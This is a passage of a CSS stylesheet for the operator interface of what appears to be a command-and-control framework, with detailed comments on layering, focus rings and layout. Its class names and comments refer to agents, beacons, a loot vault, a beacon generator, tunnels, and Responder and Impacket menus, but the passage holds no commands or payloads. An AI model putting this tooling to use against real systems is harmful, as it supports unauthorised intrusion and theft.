   No `outline:none` below. The browser's focus ring is the only
   keyboard route a tick box has, three rules in this sheet delete one
   already, and taking a fourth away inside a re-skin would be a
   regression nobody went looking for. */
input[type="checkbox"],input[type="radio"]{
  -webkit-appearance:none;appearance:none;
  width:13px;height:13px;flex:none;margin:0;padding:0;position:relative;
  background:var(--sunken);border:1px solid var(--hair);border-radius:3px;
  cursor:pointer;transition:background 0.12s,border-color 0.12s;
}
input[type="radio"]{border-radius:50%}
input[type="checkbox"]:hover,input[type="radio"]:hover{
  border-color:var(--red-dim);
}
input[type="checkbox"]:checked,input[type="radio"]:checked{
  background:var(--red);border-color:var(--red);
}
/* The tick and the dot are drawn with borders, not with an image: the
   page loads one image and this sheet fetches nothing. */
input[type="checkbox"]:checked::after{
  content:'';position:absolute;left:3px;top:0;width:4px;height:7px;
  border:solid var(--bg);border-width:0 2px 2px 0;
  transform:rotate(45deg);
}
input[type="radio"]:checked::after{
  content:'';position:absolute;inset:3px;border-radius:50%;
  background:var(--bg);
}
input[type="checkbox"]:disabled,input[type="radio"]:disabled{
  opacity:0.4;cursor:not-allowed;
}
input[type="range"]{
  -webkit-appearance:none;appearance:none;
  height:14px;background:transparent;cursor:pointer;
}
input[type="range"]::-webkit-slider-runnable-track{
  height:4px;border-radius:2px;
  background:var(--sunken);border:1px solid var(--hair);
}
input[type="range"]::-webkit-slider-thumb{
  -webkit-appearance:none;appearance:none;
  width:12px;height:12px;margin-top:-5px;border-radius:50%;
  background:var(--red);border:1px solid var(--red-dim);
  box-shadow:0 0 6px var(--red-glow);
}
input[type="range"]::-moz-range-track{
  height:4px;border-radius:2px;
  background:var(--sunken);border:1px solid var(--hair);
}
input[type="range"]::-moz-range-thumb{
  width:12px;height:12px;border-radius:50%;border:1px solid var(--red-dim);
  background:var(--red);
}

/* Header */
header{
  display:flex;align-items:center;gap:14px;padding:10px 20px;
  background:var(--surface);border-bottom:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 2px 20px rgba(255,26,26,0.08);
  /* A stacking level of its own, which the two dropdowns in here cannot
     give themselves. The `backdrop-filter` above creates a stacking
     context, so `.notif-panel` and `.settings-panel` -- absolute, and
     z-index 200 -- spend that 200 against each other and reach nothing
     outside this element. Against the page they ARE this element, which
     was static and z-index auto: the same level as any positioned
     descendant of `.main`, with document order breaking the tie, and
     `.main` comes second. Measured on 2026-12-03 with
     `document.elementFromPoint` over an open settings panel -- its top
     six pixels hit the panel, its middle hit `div.terminal`.

     50 is bounded on both sides by rules in this sheet, not chosen:
     above `.toolbar`'s 30, which is the highest level inside `.main`
     that reaches this context (`.act-menu` 120 and `.nxc-menu` 130 are
     bigger numbers trapped inside `.toolbar`'s own context, and
     `.pivot-tooltip` 300 is trapped inside `#pivot-tooltip-wrap`, which
     carries an inline `position:absolute;z-index:10` and is therefore a
     stacking context of its own -- the side panel further out would trap
     it too, but the proximate trap is that wrap, and naming the wrong
     ancestor is how somebody later "frees" the tooltip by changing a
     rule on the panel and finds 300 painting over this header); below
     `.toast-container`'s 100, so a toast still lands on top of an open
     menu -- they share this corner, and a toast is how a failure
     reaches an operator looking elsewhere. */
  position:relative;z-index:50;
}
/* object-fit is the part that matters, and it must be `contain`. The
   artwork is a raccoon in a beret holding a glowing USB stick, and the
   beret is at the very top of the frame while the hands and the stick
   are at the very bottom. `cover`, or a round border-radius mask, crops
   the top and bottom away -- exactly the parts it was chosen for. 45x40
   keeps the artwork's own 443:394, so nothing is squashed either, and a
   drop-shadow follows the raccoon's outline where a ring would have
   framed the box. */
header img{width:45px;height:40px;object-fit:contain;
  filter:drop-shadow(0 0 7px rgba(255,26,26,0.55))}
header h1{font-size:18px;font-weight:700;color:var(--red);text-shadow:0 0 15px var(--red-glow);letter-spacing:0.04em}
header .subtitle{font-size:11px;color:var(--text2);margin-left:4px}
header .spacer{flex:1}
header .status-dot{width:8px;height:8px;border-radius:50%;background:var(--green);box-shadow:0 0 6px var(--green)}
header .info{font-size:11px;color:var(--text2)}

/* Layout */
.main{display:flex;flex:1;overflow:hidden}

/* Sidebar */
.sidebar{
  width:260px;min-width:200px;background:var(--surface);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  border-right:1px solid var(--border);display:flex;flex-direction:column;
}
.sidebar h2{
  font-size:11px;text-transform:uppercase;letter-spacing:0.08em;
  color:var(--text2);padding:14px 16px 8px;
}
.agent-list{flex:1;overflow-y:auto;padding:0 8px 8px}
.agent-card{
  padding:10px 12px;margin-bottom:4px;border-radius:6px;cursor:pointer;
  border:1px solid transparent;transition:all 0.15s;
}
.agent-card:hover{background:var(--surface2);border-color:var(--border)}
.agent-card.active{
  background:rgba(255,26,26,0.10);border-color:var(--red-dim);
  box-shadow:inset 2px 0 0 var(--red);
}
.agent-card .name{font-size:13px;font-weight:600;color:var(--text)}
.agent-card .meta{font-size:11px;color:var(--text2);margin-top:2px}
.agent-card .dot{
  display:inline-block;width:7px;height:7px;border-radius:50%;margin-right:5px;vertical-align:middle;
}
.dot.online{background:var(--green);box-shadow:0 0 4px var(--green)}
.dot.stale{background:var(--yellow);box-shadow:0 0 4px var(--yellow)}
.dot.offline{background:#555}

/* Content */
.content{flex:1;display:flex;flex-direction:column;overflow:hidden}
.agent-header{
  padding:12px 20px;background:var(--surface);border-bottom:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  display:flex;align-items:center;gap:16px;
}
.agent-header .agent-name{font-size:15px;font-weight:700;color:var(--red)}
.agent-header .tag{
  font-size:10px;padding:2px 8px;border-radius:3px;
  background:rgba(255,26,26,0.1);color:var(--red);border:1px solid var(--red-dim);
}
.agent-header .detail{font-size:12px;color:var(--text2)}

/* Terminal */
.terminal-wrap{flex:1;display:flex;flex-direction:column;overflow:hidden;padding:8px 12px}
.terminal-split{flex:1;display:flex;overflow:hidden;gap:0}
.terminal-left{flex:1;display:flex;flex-direction:column;overflow:hidden;min-width:200px}
.terminal{
  flex:1;overflow-y:auto;padding:12px 16px;
  background:var(--sunken);border-radius:8px;border:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  font-family:var(--mono);font-size:13px;line-height:1.6;
}
.terminal::-webkit-scrollbar{width:6px}
.terminal::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:3px}
.t-system{color:var(--text2);font-style:italic}
.t-cmd{color:var(--red)}
.t-cmd::before{content:'❯ ';color:var(--red-dim)}
.t-output{color:var(--green);white-space:pre-wrap;word-break:break-all}
.t-error{color:#ff6666;white-space:pre-wrap}
.t-info{color:var(--yellow)}
.t-pending{color:var(--text2);animation:pulse 1.5s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:0.4}}

/* Resizer */
.resizer{
  width:6px;cursor:col-resize;background:transparent;
  display:flex;align-items:center;justify-content:center;flex-shrink:0;
  transition:background 0.15s;
}
.resizer:hover,.resizer.active{background:var(--red-dim)}
.resizer::after{
  content:'';width:2px;height:40px;border-radius:1px;
  background:var(--border);transition:background 0.15s;
}
.resizer:hover::after,.resizer.active::after{background:var(--red)}

/* Side panel */
.side-panel{
  width:420px;min-width:200px;max-width:70%;
  display:none;flex-direction:column;overflow:hidden;min-height:0;
}
.side-panel.open{display:flex}
.side-panel-header{
  display:flex;align-items:center;padding:8px 12px;gap:8px;
  background:var(--surface2);border-bottom:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  border-radius:8px 8px 0 0;
}
.side-panel-header .title{
  font-size:12px;font-weight:600;color:var(--red);text-transform:uppercase;
  letter-spacing:0.06em;flex:1;
}
.side-panel-header button{
  background:none;border:none;color:var(--text2);cursor:pointer;
  font-size:16px;padding:2px 6px;border-radius:3px;
}
.side-panel-header button:hover{color:var(--red);background:rgba(255,26,26,0.1)}
.side-panel-body{
  flex:1;overflow-y:auto;padding:12px 16px;min-height:0;
  background:var(--sunken);border-radius:0 0 8px 8px;border:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  border-top:none;font-family:var(--mono);font-size:13px;line-height:1.6;
}
.side-panel-body.pivot-layout{display:flex;flex-direction:column;overflow:hidden}
.side-panel-body::-webkit-scrollbar{width:6px}
.side-panel-body::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:3px}

/* Input */
.input-bar{
  display:flex;gap:8px;padding:8px 0;align-items:center;position:relative;
}
.input-bar .prompt{color:var(--red);font-family:var(--mono);font-size:14px;font-weight:700;white-space:nowrap}
.input-bar input{
  flex:1;background:var(--sunken);border:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  border-radius:6px;padding:10px 14px;color:var(--text);
  font-family:var(--mono);font-size:13px;outline:none;
}
.input-bar .ghost{
  position:absolute;left:0;top:0;right:0;bottom:0;
  padding:10px 14px;color:var(--text2);opacity:0.4;
  font-family:var(--mono);font-size:13px;pointer-events:none;
  white-space:nowrap;overflow:hidden;
}
.input-bar input:focus{border-color:var(--red-dim);box-shadow:0 0 8px rgba(255,26,26,0.15)}
.input-bar input::placeholder{color:var(--text2)}
.input-bar button{
  padding:10px 18px;background:var(--red-dim);color:#fff;border:none;
  border-radius:6px;font-size:13px;font-weight:600;cursor:pointer;
  font-family:var(--sans);transition:background 0.15s;
}
.input-bar button:hover{background:var(--red)}

/* Autocomplete dropdown */
.ac-dropdown{
  position:absolute;bottom:100%;left:0;right:80px;
  background:var(--raised);border:1px solid var(--border);border-radius:6px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  max-height:200px;overflow-y:auto;display:none;z-index:10;
  box-shadow:0 -4px 20px rgba(0,0,0,0.5);
}
.ac-dropdown.open{display:block}
.ac-item{
  padding:6px 14px;font-family:var(--mono);font-size:12px;cursor:pointer;
  color:var(--text);transition:background 0.1s;display:flex;align-items:center;gap:8px;
}
.ac-item:hover,.ac-item.selected{background:rgba(255,26,26,0.12);color:var(--red)}
.ac-item .hint{color:var(--text2);font-size:11px;margin-left:auto}

/* Action bar.
   Still `.toolbar`, still the first child of `.terminal-wrap`, because
   static/agent.js appends its own button to this element and inserts
   its stream directly after it (static/agent.js:245,:667) -- a re-skin
   that moves the box another file reaches into is not a re-skin. (That
   button's label is not written here on purpose: test_c2_agent_gui
   forbids this file from naming it, so a missing agent.js costs only
   that button.)
   What changed is what it holds: the sixteen flat buttons that wrapped to
   two lines at 1440px are four groups, and the group that is open says so
   with the olive accent. */
.toolbar{
  display:flex;gap:6px;padding:8px 12px;flex-wrap:wrap;
  position:relative;z-index:30;
  background:var(--surface);border-radius:8px;border:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
}
/* Direct children only. The group menus and the Impacket menu are
   appended INTO this bar, so a descendant selector styled their rows as
   toolbar buttons -- which is how `.act-item`'s own rule came to lose: one
   class against a class and a type. */
.toolbar > button{
  padding:6px 14px;background:var(--surface2);color:var(--text);border:1px solid var(--hair);
  border-radius:5px;font-size:12px;cursor:pointer;font-family:var(--sans);transition:all 0.15s;
  display:flex;align-items:center;gap:5px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
}
.toolbar > button:hover{background:rgba(255,26,26,0.15);border-color:var(--red-dim);color:var(--red)}
.toolbar > button .ico{font-size:14px}
/* A group button, and the one that is open. The chevron turns rather than
   being swapped, so the open state needs no second icon. */
.act-group{letter-spacing:0.01em}
.act-group .act-caret{
  width:0.7em;height:0.7em;margin-left:2px;color:var(--text2);
  transition:transform 0.15s,color 0.15s;
}
.toolbar > button.act-group:hover{
  background:var(--olive-glow);border-color:var(--olive-dim);color:var(--olive);
}
.toolbar > button.act-group.open{
  background:var(--olive-glow);border-color:var(--olive);color:var(--olive);
}
.act-group.open .act-caret{transform:rotate(90deg);color:var(--olive)}
.act-menu{
  position:absolute;top:calc(100% + 6px);left:6px;z-index:120;
  min-width:296px;max-width:360px;
  background:var(--raised);border:1px solid var(--olive-dim);border-radius:8px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 12px 36px rgba(0,0,0,0.6);padding:6px 0;overflow:hidden;
}
.act-menu-head{
  display:flex;align-items:center;gap:7px;padding:6px 13px 8px;
  font-size:10px;font-weight:700;text-transform:uppercase;letter-spacing:0.09em;
  color:var(--olive);border-bottom:1px solid var(--hair);margin-bottom:4px;
}
.act-item{
  display:flex;align-items:flex-start;gap:10px;width:100%;
  padding:7px 13px;background:none;border:none;cursor:pointer;text-align:left;
  color:var(--text);font-family:var(--sans);transition:background 0.1s;
}
.act-item:hover,.act-item:focus{background:var(--olive-glow);outline:none}
.act-item .ico{font-size:15px;color:var(--olive);margin-top:1px}
.act-item:hover .ico{color:var(--olive)}
.act-text{flex:1;min-width:0}
.act-label{display:block;font-size:12px;font-weight:600;color:var(--text)}
.act-item:hover .act-label{color:var(--olive)}
/* The subtitle is the whole reason this is a menu and not a row of
   buttons: sixteen labels said what a thing was called and never what it
   did. */
.act-sub{display:block;font-size:10px;color:var(--text2);margin-top:1px;line-height:1.4}
.act-key{
  flex:none;margin-top:1px;padding:1px 6px;border-radius:4px;
  border:1px solid var(--hair);background:rgba(255,255,255,0.04);
  font-family:var(--mono);font-size:9px;color:var(--text2);white-space:nowrap;
}
.act-item:hover .act-key{border-color:var(--olive-dim);color:var(--olive)}

/* File browser */
.filebrowser{display:flex;gap:0;height:100%;min-height:0}
.fb-tree{
  width:180px;min-width:120px;flex-shrink:0;overflow-y:auto;overflow-x:hidden;
  border-right:1px solid var(--border);padding:6px 0;font-size:12px;
  font-family:var(--mono);
}
.fb-tree::-webkit-scrollbar{width:4px}
.fb-tree::-webkit-scrollbar-thumb{background:var(--red-dim);border-radius:2px}
.fb-tree-node{
  display:flex;align-items:center;gap:4px;padding:3px 8px;cursor:pointer;
  color:var(--text2);white-space:nowrap;transition:all 0.1s;border-radius:3px;margin:0 4px;
}
.fb-tree-node:hover{background:rgba(255,26,26,0.08);color:var(--text)}
.fb-tree-node.active{background:rgba(255,26,26,0.15);color:var(--red)}
.fb-tree-node .t-ico{flex-shrink:0;font-size:12px;display:inline-flex;align-items:center}
.fb-tree-node .t-name{overflow:hidden;text-overflow:ellipsis}
.fb-tree-children{padding-left:12px}
.fb-main{flex:1;display:flex;flex-direction:column;min-width:0;min-height:0}
.fb-path{
  display:flex;align-items:center;gap:8px;padding:6px 10px;flex-shrink:0;
  font-family:var(--mono);font-size:12px;color:var(--text2);
  border-bottom:1px solid rgba(255,255,255,0.03);
}
.fb-path button{
  background:var(--surface2);color:var(--text);border:1px solid var(--border);
  border-radius:4px;padding:3px 10px;font-size:11px;cursor:pointer;font-family:var(--mono);
}
.fb-path button:hover{border-color:var(--red-dim);color:var(--red)}
.fb-list{flex:1;overflow-y:auto;min-height:0;padding:0 2px}
.fb-entry{
  display:flex;align-items:center;gap:8px;padding:4px 8px;
  border-radius:4px;cursor:pointer;font-family:var(--mono);font-size:12px;
  transition:background 0.1s;
}
.fb-entry:hover{background:rgba(255,26,26,0.06)}
.fb-entry.selected{background:rgba(255,26,26,0.12)}
.fb-entry .ico{font-size:14px}
.fb-entry.dir .name{color:var(--red)}
.fb-entry.file .name{color:var(--text)}
.fb-entry .name{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.fb-entry .size{color:var(--text2);font-size:11px;flex-shrink:0;min-width:60px;text-align:right}
.fb-entry .mtime{color:var(--text2);font-size:10px;flex-shrink:0;min-width:100px}
.fb-entry .ftype{
  font-size:9px;padding:1px 5px;border-radius:3px;flex-shrink:0;
  background:rgba(255,255,255,0.04);color:var(--text2);text-transform:uppercase;min-width:40px;text-align:center;
}
.fb-entry .ftype.code{background:rgba(51,255,51,0.08);color:#55cc55}
.fb-entry .ftype.cert{background:rgba(255,100,100,0.1);color:#ff8888}
.fb-entry .ftype.binary{background:rgba(255,165,0,0.1);color:#ffaa55}
.fb-entry .ftype.archive{background:rgba(187,102,204,0.1);color:#bb88dd}
.fb-entry .ftype.database{background:rgba(85,136,204,0.1);color:#5588cc}
.fb-entry .ftype.image{background:rgba(0,200,200,0.1);color:#44cccc}
.fb-entry .perm{color:var(--text2);font-size:10px;flex-shrink:0;min-width:80px;font-family:var(--mono)}
.fb-entry .actions{display:none;gap:4px;flex-shrink:0}
.fb-entry:hover .actions{display:flex}
.fb-entry .actions button{
  background:var(--surface2);color:var(--text2);border:1px solid var(--border);
  border-radius:3px;padding:2px 7px;font-size:10px;cursor:pointer;
  font-family:var(--mono);transition:all 0.1s;white-space:nowrap;
}
.fb-entry .actions button:hover{border-color:var(--red-dim);color:var(--red);background:rgba(255,26,26,0.1)}
.fb-detail{
  flex-shrink:0;border-top:1px solid var(--border);padding:10px 12px;
  font-family:var(--mono);font-size:11px;max-height:180px;overflow-y:auto;
  background:var(--sunken);
}
.fb-detail .fd-header{display:flex;align-items:center;gap:8px;margin-bottom:8px}
.fb-detail .fd-header .fd-ico{font-size:19px;color:var(--text2);display:inline-flex;align-items:center}
.fb-detail .fd-header .fd-name{font-weight:700;font-size:13px;color:#fff;flex:1;word-break:break-all}
.fb-detail .fd-grid{display:grid;grid-template-columns:80px 1fr;gap:2px 10px}
.fb-detail .fd-lbl{color:var(--text2);text-align:right}
.fb-detail .fd-val{color:var(--text);word-break:break-all}
.fb-detail .fd-val.highlight{color:var(--green)}
.fb-detail .fd-val.warn{color:var(--orange)}
.fd-actions{display:flex;gap:6px;margin-top:10px;flex-wrap:wrap}
.fd-btn{
  padding:4px 10px;border:1px solid var(--hair);border-radius:5px;
  background:var(--surface2);color:var(--text);font-size:11px;cursor:pointer;
  display:flex;align-items:center;gap:5px;transition:all 0.15s;
}
.fd-btn:hover{background:var(--bg3);border-color:var(--text2)}
.fd-btn.dl{border-color:var(--green-dim);color:var(--green)}
.fd-btn.dl:hover{background:rgba(0,200,83,0.1)}
.fd-btn.loot{border-color:var(--orange-dim,var(--orange));color:var(--orange)}
.fd-btn.loot:hover{background:rgba(255,152,0,0.1)}
.fd-btn.up{border-color:var(--blue-dim,var(--blue));color:var(--blue,#42a5f5)}
.fd-btn.up:hover{background:rgba(66,165,245,0.1)}
.loot-overlay{
  position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(4,6,11,0.62);
  backdrop-filter:var(--glass-strong);-webkit-backdrop-filter:var(--glass-strong);
  z-index:9999;display:flex;align-items:center;justify-content:center;
}
/* The dialog body every overlay in this page borrows -- AV/EDR, RDP/VNC,
   RelayKing, Responder, the beacon generator, listeners, the tunnel and
   the loot vault all render into one of these. So this rule is the glass
   vocabulary for all of them at once, and the three that have their own
   shells (.c2pe-panel, .c2pe-lib-panel, .burp-panel) repeat it rather
   than inventing a second one. */
.loot-panel{
  background:var(--surface);border:1px solid var(--border);border-radius:10px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 18px 54px rgba(0,0,0,0.62);
  padding:20px;min-width:400px;max-width:600px;max-height:70vh;overflow-y:auto;
  position:relative;
}
.loot-panel h2{
  margin:0 0 14px;font-size:14px;color:var(--text);font-weight:700;
  letter-spacing:0.02em;
  display:flex;align-items:center;gap:9px;padding-bottom:10px;
  border-bottom:1px solid var(--hair);
}
.loot-panel h2 .ico{font-size:17px;color:var(--red)}
.loot-close{
  position:absolute;top:12px;right:12px;background:none;border:1px solid transparent;
  color:var(--text2);cursor:pointer;font-size:14px;line-height:1;border-radius:5px;
  padding:4px 6px;transition:all 0.15s;
}
.loot-close:hover{color:var(--red);border-color:var(--red-dim);background:rgba(255,26,26,0.1)}
.loot-loading,.loot-empty{color:var(--text2);font-size:13px}
.loot-list{display:flex;flex-direction:column;gap:4px}
.loot-item{
  display:flex;align-items:center;gap:10px;padding:8px;border-radius:5px;
  background:var(--bg2);border:1px solid transparent;
}
.loot-item:hover{background:var(--bg3);border-color:var(--hair)}
.loot-ico{font-size:17px;color:var(--text2)}
.loot-info{flex:1;min-width:0}
.loot-name{display:block;color:var(--green);font-size:12px;text-decoration:none;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.loot-name:hover{text-decoration:underline}
.loot-meta{font-size:10px;color:var(--text2)}
.loot-dl{
  color:var(--green);text-decoration:none;font-size:14px;padding:4px 7px;
  background:none;border:1px solid transparent;border-radius:5px;cursor:pointer;
  display:inline-flex;align-items:center;transition:all 0.15s;
}
.loot-dl:hover{color:var(--text);border-color:var(--green-dim);background:rgba(51,255,51,0.08)}
.pcard{
  border:1px solid var(--border);background:var(--surface2);border-radius:7px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  padding:11px;margin-bottom:8px;overflow-wrap:anywhere;
}
.pcard-head{
  display:flex;align-items:center;gap:10px;flex-wrap:wrap;
  padding-bottom:8px;margin-bottom:9px;border-bottom:1px solid var(--border);
  font-size:12px;color:var(--text2);
}
.pcard-head b{font-family:var(--mono);color:var(--text)}
.pcard-head button{margin-left:auto}
.pcard-pill{
  display:inline-block;padding:1px 8px;border-radius:9px;font-size:10px;
  border:1px solid var(--border);background:var(--surface2);color:var(--text2);
}
.pcard-pill-ok{border-color:var(--green-dim);color:var(--green)}
.pcard-two{display:grid;grid-template-columns:1fr 1.15fr;gap:14px}
/* The columns must be `div` elements -- this is what gives each its width. */
.pcard-two>div{min-width:0}
@media (max-width:760px){.pcard-two{grid-template-columns:1fr}}
.pcard-col-h{
  margin:0 0 6px;font-size:10px;letter-spacing:1px;text-transform:uppercase;
  color:var(--text2);
}
.pcard-kv{
  display:grid;grid-template-columns:52px 1fr;gap:2px 10px;font-size:11px;
  font-family:var(--mono);
}
/* Children must alternate label then value: these two rules style the odd
   children as labels and the even as values, so `drawTunnel` must emit them
   in that order. */
.pcard-kv>:nth-child(odd){color:var(--text2);text-align:right}
.pcard-kv>:nth-child(even){color:var(--text);word-break:break-all}
.pcard-port{font-family:var(--mono);font-size:22px;color:var(--green)}
.pcard-port small{display:block;font-size:11px;color:var(--text2)}
.pcard-warn{
  margin:8px 0;padding:6px 9px;font-size:11px;color:var(--yellow);
  border-left:3px solid var(--yellow);background:rgba(255,204,0,0.07);
}
.pcard-hint{margin:8px 0 3px;font-size:11px;color:var(--text2)}
.pcard-cmd{
  display:block;margin:0;padding:6px 8px;border-radius:4px;
  background:var(--sunken);border:1px solid var(--border);
  font-family:var(--mono);font-size:11px;color:var(--text);
  overflow-x:auto;white-space:pre;
}
.pcard-cmd-alt{color:var(--text2)}
.fb-upload-zone{
  border:2px dashed var(--border);border-radius:6px;padding:12px;margin:6px 8px;
  text-align:center;color:var(--text2);font-size:11px;cursor:pointer;
  transition:all 0.15s;flex-shrink:0;
}
.fb-upload-zone:hover,.fb-upload-zone.drag-over{
  border-color:var(--red-dim);color:var(--red);background:rgba(255,26,26,0.05);
}

/* Empty state */
.empty{flex:1}

/* Toast container */
.toast-container{
  position:fixed;top:54px;right:16px;z-index:100;
  display:flex;flex-direction:column;gap:8px;pointer-events:none;
  max-width:380px;
}
.toast{
  pointer-events:auto;
  display:flex;align-items:flex-start;gap:10px;
  padding:12px 16px;border-radius:8px;
  background:var(--surface);border:1px solid var(--border);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 4px 24px rgba(0,0,0,0.5);
  font-size:12px;color:var(--text);
  animation:toast-in 0.3s ease-out;
  transition:opacity 0.3s,transform 0.3s;
}
.toast.fade-out{opacity:0;transform:translateX(40px)}
/* The dismiss. Aligned to the top edge beside the text rather than
   floating over it, because a toast's own title is the thing a reader is
   aiming at and a control on top of it would be the wrong hit. */
.toast .t-x{
  flex-shrink:0;align-self:flex-start;margin:-2px -6px 0 2px;
  background:none;border:1px solid transparent;border-radius:4px;
  color:var(--text2);cursor:pointer;font-size:12px;line-height:1;
  padding:2px 5px;font-family:var(--sans);
}
.toast .t-x:hover{color:var(--red);border-color:var(--red-dim);
  background:rgba(255,26,26,0.1)}
.toast .t-icon{font-size:17px;flex-shrink:0;line-height:1;margin-top:1px;color:var(--text2)}
.toast.t-success .t-icon{color:var(--green)}
.toast.t-warning .t-icon{color:var(--orange)}
.toast.t-error .t-icon{color:#ff6666}
.toast.t-info .t-icon{color:var(--red)}
.toast .t-body{flex:1;min-width:0}
.toast .t-title{font-weight:700;font-size:12px;margin-bottom:2px}
.toast .t-msg{color:var(--text2);font-size:11px;word-break:break-word}
.toast.t-success{border-color:var(--green-dim)}
.toast.t-success .t-title{color:var(--green)}
.toast.t-warning{border-color:var(--orange)}
.toast.t-warning .t-title{color:var(--orange)}
.toast.t-error{border-color:#cc3333}
.toast.t-error .t-title{color:#ff6666}
.toast.t-info{border-color:var(--red-dim)}
.toast.t-info .t-title{color:var(--red)}
@keyframes toast-in{from{opacity:0;transform:translateX(40px)}to{opacity:1;transform:translateX(0)}}

/* Topbar icon buttons */
.topbar-ico-btn{
  display:inline-flex;align-items:center;justify-content:center;
  background:rgba(255,255,255,0.03);border:1px solid var(--hair);cursor:pointer;
  font-size:16px;line-height:1;color:var(--text2);padding:6px;margin-left:6px;
  border-radius:6px;transition:all 0.15s;
}
.topbar-ico-btn:hover{
  color:var(--red);border-color:var(--red-dim);background:rgba(255,26,26,0.1);
}

/* The Operator Shell's glyph.
   Every other button in this bar is a colour emoji. This one was two bare
   characters -- U+25AE and an underscore -- which took the bar's grey from
   `color` and sat on the 18px line box's baseline, so between a plug and a
   diamond it read as stray text rather than a button.
   It is not made into an emoji because it is not another tool: it is the
   only terminal in the header, and the page's own monospace and red say so.
   The size is set here rather than inherited, because the button's 18px is
   an emoji size and this is type. */
.opshell-glyph{
  display:inline-block;vertical-align:middle;
  font-family:var(--mono);font-size:11px;font-weight:600;letter-spacing:0.5px;
  color:#ff4d4d;border:1px solid rgba(255,26,26,0.45);border-radius:3px;
  padding:3px 4px 3px 3px;background:rgba(255,26,26,0.08);
  transition:color 0.15s,border-color 0.15s,background 0.15s;
}
.topbar-ico-btn:hover .opshell-glyph{
  color:#ff6b6b;border-color:rgba(255,26,26,0.8);background:rgba(255,26,26,0.16);
}
.opshell-cursor{animation:opshell-blink 1.1s steps(1) infinite}
@keyframes opshell-blink{50%{opacity:0}}
/* A blinking element is what this query exists for, and the glyph still
   reads as a prompt standing still. */
@media (prefers-reduced-motion:reduce){
  .opshell-cursor{animation:none}
}

/* The Operator Shell's card.
   A flex sibling of .content inside .main, and .content is hidden while it
   is there: .main is a row holding the 260px agent list beside .content, so
   a layer positioned over .main would cover the list this layout keeps
   clickable, and two flex:1 siblings would split the column in half.
   The 8px margin is what makes the frame and the shadow visible at all; it
   costs the terminal 2 columns and 1 row (measured at 1440x900). */
.opshell-card{
  flex:1;display:flex;flex-direction:column;overflow:hidden;margin:8px;
  background:var(--surface);border:1px solid var(--border);border-radius:8px;
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  box-shadow:0 8px 32px rgba(0,0,0,0.6);
}
.opshell-chrome{
  display:flex;align-items:center;gap:10px;flex:none;
  padding:8px 16px;border-radius:8px 8px 0 0;
  background:linear-gradient(to bottom,var(--surface2),var(--surface));
  border-bottom:1px solid var(--border);
  font-family:var(--mono);font-size:12px;color:var(--text);
}
.opshell-title{flex:1;min-width:0;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.opshell-ctl{
  background:none;border:none;cursor:pointer;font-family:var(--mono);
  font-size:18px;line-height:1;color:var(--text2);padding:4px 8px;
  border-radius:3px;transition:color 0.15s,background 0.15s;
  /* Both controls are glyph-only buttons, so they are centred boxes of one
     size -- without that the two differed in width. */
  display:inline-flex;align-items:center;justify-content:center;
  min-width:26px;min-height:26px;
}
/* The `_` needs more than a centred box, and this is the part a test
   cannot see: centring aligns the LINE BOX, while an underscore's ink sits
   below the baseline and the cross's sits above it. Measured in the
   browser on 2026-11-25 with a canvas and `actualBoundingBox*` at this
   18px size: the underscore's ink centre is 4.56px BELOW the baseline, the
   cross's 5.27px above it, so the glyph is lifted by their difference,
   9.83px -- 0.546em, written as 0.55em. The first attempt centred the box
   and changed nothing visible, which the picture showed and the test did
   not. */
.opshell-ctl-min{transform:translateY(-0.55em)}
.opshell-ctl:hover{color:var(--text);background:rgba(255,26,26,0.12)}
#opshell-body{flex:1;min-height:0;overflow:auto;padding:12px 16px;font-size:13px;color:var(--text)}
/* The status strip. Its bleed to the card's edge is the body's 16px
   padding above, so the divider runs edge to edge; change one and the
   other. The pill is modelled on .pcard-pill and is its own rule: that
   one belongs to the tunnel panel's cards (drawTunnel). */
.opshell-strip{
  display:flex;flex-wrap:wrap;align-items:center;gap:6px 10px;
  margin:0 -16px 10px;padding:0 16px 8px;
  border-bottom:1px solid var(--border);
  font-family:var(--mono);font-size:11px;color:var(--text2);
}
.opshell-who{min-width:0;word-break:break-all;color:var(--text)}
.opshell-pill{
  display:inline-block;padding:1px 8px;border-radius:9px;font-size:10px;
  border:1px solid var(--border);background:var(--surface2);color:var(--text2);
}
.opshell-pill-root{border-color:var(--orange);color:var(--orange)}
.opshell-pill-rec{border-color:var(--red-dim);color:var(--red)}
.opshell-pill-ok{border-color:var(--green-dim);color:var(--green)}
/* The one-off note above the body, for what a reload could not put back.
   flex:none so it takes its own height and leaves the body the rest. */
.opshell-note{flex:none;padding:10px 16px 0}
/* The live terminal's room. #opshell-term is empty when the page measures
   it, so as a plain block it is as tall as nothing and every session would
   be measured at the floor. The wrapper is at least the body's height --
   which is why #opshell-body above is flex:1, the definite height the
   percentage resolves against -- and the host takes what the strip and the
   footnote leave. Four declarations, one mechanism: delete display:flex or
   that flex:1 and the host measures 0. min-height and not height, so that a
   card too short for the terminal gives the host its 72px floor and the
   body's own overflow:auto scrolls, as it did before the wrapper; with
   height:100% the host shrank toward 0 and the terminal was clipped away
